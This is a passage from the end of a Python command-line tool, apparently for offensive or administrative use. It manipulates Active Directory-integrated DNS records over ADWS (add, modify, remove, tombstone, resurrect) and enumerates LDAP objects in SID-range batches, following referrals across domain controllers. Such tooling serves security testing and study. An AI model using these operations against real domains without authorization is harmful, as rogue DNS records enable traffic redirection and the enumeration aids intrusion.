        elif options.dns_add:
            if not options.dns_ip:
                logging.critical("--dns-add requires --dns-ip")
                raise SystemExit(1)
            add_dns_record_adws(
                fqdn_record=options.dns_add,
                ip_addr=options.dns_ip,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
                allow_multiple=options.allow_multiple,
                ttl=options.ttl,
                tcp=options.tcp,
            )

        elif options.dns_modify:
            if not options.dns_ip:
                logging.critical("--dns-modify requires --dns-ip")
                raise SystemExit(1)
            modify_dns_record_adws(
                fqdn_record=options.dns_modify,
                new_ip=options.dns_ip,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
                ttl=options.ttl,
                tcp=options.tcp,
            )

        elif options.dns_remove:
            if not options.ldapdelete and not options.dns_ip:
                logging.critical("--dns-remove requires --dns-ip unless --ldapdelete is specified")
                raise SystemExit(1)
            remove_dns_record_adws(
                fqdn_record=options.dns_remove,
                ip_to_remove=options.dns_ip if options.dns_ip else "",
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
                tcp=options.tcp,
                ldapdelete=options.ldapdelete,
            )

        elif options.dns_tombstone:
            tombstone_dns_record_adws(
                fqdn_record=options.dns_tombstone,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
                tcp=options.tcp,
            )

        elif options.dns_resurrect:
            resurrect_dns_record_adws(
                fqdn_record=options.dns_resurrect,
                username=username,
                ip=remoteName,
                domain=domain,
                auth=auth,
                tcp=options.tcp,
            )

        # Enumeration / Pull operations (default)
        else:
            if not ldap_query or all(q is None for q in ldap_query):
                logging.critical("No operation specified. Use --help for available options.")
                raise SystemExit()

            attributes = None if options.filter is None else [attr.strip() for attr in options.filter.split(",")]
            try:
                attributes = ADWSConnect._select_attributes(attributes, options.exclude_attribute)
            except ValueError as error:
                parser.error(str(error))

            client = ADWSConnect.pull_client(
                ip=remoteName,
                domain=domain,
                username=username,
                auth=auth,
            )

            for current_query in ldap_query:
                if not current_query:
                    continue

                if options.start_sid is not None:
                    sid_queries = ADWSConnect.sid_range_queries(
                        current_query, options.start_sid, options.end_sid
                    )
                    sid_count = (
                        ADWSConnect._sid_parts(options.end_sid)[-1]
                        - ADWSConnect._sid_parts(options.start_sid)[-1]
                        + 1
                    )
                    sid_query_count = (
                        sid_count + ADWSConnect.SID_RANGE_QUERY_CHUNK_SIZE - 1
                    ) // ADWSConnect.SID_RANGE_QUERY_CHUNK_SIZE
                else:
                    sid_queries = [(current_query, None, None)]
                    sid_query_count = 1

                # In multi-DC forests, if the connected DC does not host the
                # partition targeted by options.distinguishedname, ADWS returns
                # a referral. We cannot swap the transport mid-enumeration
                # because the enumeration context (enum_ctx) issued by the
                # original DC is invalidated on the referred DC. Instead, we
                # open a fresh pull client on the referred DC and restart the
                # enumeration from scratch. Subsequent SID batches use the same
                # referred client since the same referral would repeat.
                referred_client = None

                for sid_query_index, (
                    sid_query,
                    chunk_start_sid,
                    chunk_end_sid,
                ) in enumerate(sid_queries, start=1):
                    if chunk_start_sid is not None:
                        print(
                            f"[*] Collecting SID batch {sid_query_index}/"
                            f"{sid_query_count}: {chunk_start_sid} through "
                            f"{chunk_end_sid}",
                            file=sys.stderr,
                            flush=True,
                        )
                    active_client = referred_client if referred_client else client
                    try:
                        active_client.pull(
                            sid_query,
                            options.distinguishedname,
                            attributes,
                            print_incrementally=False,
                            parse_values=options.parse,
                            data_path=options.data_file,
                            print_results=options.print_results,
                            start_sid=chunk_start_sid,
                            end_sid=chunk_end_sid,
                            include_sd_flags=not options.no_sdflags,
                            exclude_attributes=options.exclude_attribute,
                        )
                    except ADWSReferralError as ref_err:
                        target_dc = ref_err.target_dc
                        if not target_dc:
                            print(
                                "[!] LDAP referral without extractable DC hostname; cannot follow",
                                file=sys.stderr, flush=True,
                            )
                            raise
                        print(
                            f"[!] LDAP referral: partition is hosted on {target_dc}",
                            file=sys.stderr, flush=True,
                        )
                        print(
                            f"[*] Restarting enumeration on {target_dc} "
                            f"(cross-domain: the enum_ctx is invalidated on swap, "
                            f"so a fresh Enumerate is required)",
                            file=sys.stderr, flush=True,
                        )
                        import socket as _socket
                        try:
                            target_ip = _socket.gethostbyname(target_dc)
                        except _socket.gaierror as _gai:
                            print(
                                f"[!] Cannot resolve {target_dc}: {_gai}. "
                                f"Add an entry to /etc/hosts or use -dc {target_dc}.",
                                file=sys.stderr, flush=True,
                            )
                            raise
                        referred_client = ADWSConnect.pull_client(
                            ip=target_ip,
                            domain=domain,
                            username=username,
                            auth=auth,
                        )
                        referred_client.pull(
                            sid_query,
                            options.distinguishedname,
                            attributes,
                            print_incrementally=False,
                            parse_values=options.parse,
                            data_path=options.data_file,
                            print_results=options.print_results,
                            start_sid=chunk_start_sid,
                            end_sid=chunk_end_sid,
                            include_sd_flags=not options.no_sdflags,
                            exclude_attributes=options.exclude_attribute,
                        )

    except Exception as e:
        logging.exception("Operation failed: %s", e)
        raise SystemExit(1)


if __name__ == "__main__":
    run_cli()
